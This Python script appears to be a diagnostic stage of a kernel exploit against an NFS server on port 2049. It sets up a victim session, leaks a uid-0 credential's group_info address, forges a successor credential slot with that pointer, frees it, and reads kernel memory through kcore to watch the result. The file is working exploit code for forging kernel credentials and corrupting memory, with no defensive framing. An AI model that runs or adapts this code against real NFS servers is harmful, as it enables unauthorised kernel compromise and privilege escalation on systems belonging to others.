#!/usr/bin/env python3
"""o8_diag.py -- inspect every slot cred of a fresh victim before any forged
free, then arm ONE successor with gi=A0 and dump the forged cred from kcore.

Finds slot creds whose cr_principal/cr_raw/cr_targ/cr_gss are non-zero (the
'garbage principal' kfree hazard) and verifies that arm_for() really zeroes
them before free_svc_cred runs.
"""
import os
import struct
import sys

HOST = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
PORT = int(sys.argv[2] if len(sys.argv) > 2 else "2049")
os.environ["TF_KC"] = "1"
os.environ.setdefault("TF_QUIET", "1")

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
sys.argv = [sys.argv[0], HOST, str(PORT), "endgame"]

import o8_fake_gi as O                                          # noqa: E402
T, Z = O.T, O.Z


def slot_dump(sid, label):
    s = T.KCX.sess(sid)
    if not s:
        print("[!] session not found")
        return []
    out = []
    for k in range(42):
        a = T.KCX.q(s + 176 + 8 * k)
        try:
            raw = T.KCX.read(a, 72)
        except Exception:                                      # noqa: BLE001
            continue
        r = Z.parse_slot_bytes(raw) or {}
        r["slot"] = k
        r["addr"] = a
        out.append(r)
    bad = [r for r in out if r.get("principal") or r.get("raw")
           or r.get("targ") or r.get("gss")]
    print("[%s] %d slots; creds with nonzero principal/raw/targ/gss: %d"
          % (label, len(out), len(bad)), flush=True)
    for r in bad:
        print("   slot %2d addr=%#x uid=%d gi=%#x flavor=%d raw=%#x "
              "princ=%#x targ=%#x gss=%#x"
              % (r["slot"], r["addr"], r["uid"], r["gi"], r["flavor"],
                 r["raw"], r["principal"], r["targ"], r["gss"]), flush=True)
        T.rec("o8_badcred", label=label, slot=r["slot"], addr=T.hx(r["addr"]),
              uid=r["uid"], gi=T.hx(r["gi"]), raw=T.hx(r["raw"]),
              principal=T.hx(r["principal"]), targ=T.hx(r["targ"]),
              gss=T.hx(r["gss"]))
    # also report any slot carrying GROUP_INFO or A0-like values
    for r in out:
        if r.get("gi") in (0xFFFFFE0000000008,):
            T.rec("o8_groupinfo_slot", label=label, slot=r["slot"],
                  addr=T.hx(r["addr"]), gi=T.hx(r["gi"]))
    return out


def main():
    ch = T._new_chain()
    sid, offmap, info = O.setup_victim(ch)
    idx_of = {o: i for i, o in offmap.items()}
    top = idx_of.get(O.TOP_OFF)
    st, q = O.prime_uid(ch, sid, top, 0, 0, (), "o8_prime0")
    print("[*] uid0 prime slot %d -> %s" % (top, Z.status_name(st)),
          flush=True)
    recs, anchor = O.leak_map(ch, sid, offmap)
    A0 = None
    for idx, r in recs.items():
        if idx == top and r["uid"] == 0:
            A0 = r["gi"]
    print("[*] A0=%#x kc=%s" % (A0, O.gread(A0, 16)), flush=True)
    slot_dump(sid, "before")
    # arm one pair with gi=A0 (no free), then dump the forged successor
    w, t = anchor  # the pair gradient_blob used; successor was disarmed
    print("[*] forging pair %d->%d with gi=%#x" % (w, t, A0), flush=True)
    O.forge_gi(ch, sid, w, t, A0, 0x0BADF00D, 0, "o8diag_forge")
    s = T.KCX.sess(sid)
    a = T.KCX.q(s + 176 + 8 * t)
    raw = T.KCX.read(a, 72)
    r = Z.parse_slot_bytes(raw)
    print("[*] forged successor slot %d addr=%#x %s"
          % (t, a, {k: (hex(v) if isinstance(v, int) and k != "uid"
                        and k != "gid" else v) for k, v in r.items()}),
          flush=True)
    T.rec("o8_forged", slot=t, addr=T.hx(a), **{k: (T.hx(v) if isinstance(v, int)
                                                   else v)
                                                for k, v in r.items()})
    # free it and watch usage of A0
    u0 = O.gread(A0, 8)
    import time as _tm
    _t0 = _tm.time()
    st, q2, tried = T.free_slot(ch, sid, t, "o8diag_free")
    for _ms in (0, 5, 20, 50, 100, 200, 500, 1000, 2000, 4000):
        _wait = _ms / 1000.0 - (_tm.time() - _t0)
        if _wait > 0:
            _tm.sleep(_wait)
        print("[t+%4dms] A0=%s" % (_ms, O.gread(A0, 8)), flush=True)
    u1 = O.gread(A0, 8)
    a = T.KCX.q(s + 176 + 8 * t)
    r2 = Z.parse_slot_bytes(T.KCX.read(a, 72))
    print("[*] free_slot(%d) -> %s q=%s tried=%s ; usage(A0) %s -> %s"
          % (t, Z.status_name(st), q2, tried, u0, u1), flush=True)
    print("[*] slot %d after free: uid=%d gi=%#x flavor=%d princ=%#x gss=%#x"
          % (t, r2["uid"], r2["gi"], r2["flavor"], r2["principal"],
             r2["gss"]), flush=True)
    T.rec("o8_slot_after_free", slot=t, uid=r2["uid"], gi=T.hx(r2["gi"]),
          status=st, seqid=q2, tried=tried)
    # is the cache entry for uid 0 still pointing at A0?
    r3 = O.gread(A0, 16)
    print("[*] A0 now kcore=%s" % (r3,), flush=True)
    T.rec("o8_diag_result", A0=T.hx(A0), pair=[w, t], free=st,
          usage_before=u0, usage_after=u1, after=r3)
    return 0


if __name__ == "__main__":
    sys.exit(main())
